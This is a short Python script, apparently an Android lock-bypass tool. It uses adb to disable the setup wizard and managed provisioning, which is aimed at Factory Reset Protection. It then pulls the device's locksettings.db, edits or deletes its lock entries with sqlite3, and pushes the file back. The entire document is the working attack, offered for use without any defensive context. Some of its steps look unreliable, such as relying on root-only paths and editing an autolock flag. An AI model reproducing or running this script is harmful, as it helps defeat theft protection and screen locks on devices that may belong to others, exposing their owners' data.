# Bypass FRP, Pattern, PIN, Password
import os

def bypass_locks():
    print("[+] Bypassing Screen Lock...")
    os.system("adb shell pm disable-user --user 0 com.google.android.setupwizard")
    os.system("adb shell pm disable-user --user 0 com.android.managedprovisioning")

    os.system("adb pull /data/system/locksettings.db")
    if os.path.exists("locksettings.db"):
        os.system('sqlite3 locksettings.db "UPDATE locksettings SET value = 0 WHERE name = \'lock_pattern_autolock\';"')
        os.system('sqlite3 locksettings.db "DELETE FROM locksettings WHERE name = \'lockscreen.password_type\';"')
        os.system("adb push locksettings.db /data/system/")
        os.system("adb shell chmod 600 /data/system/locksettings.db")
        print("[+] Locks Removed!")
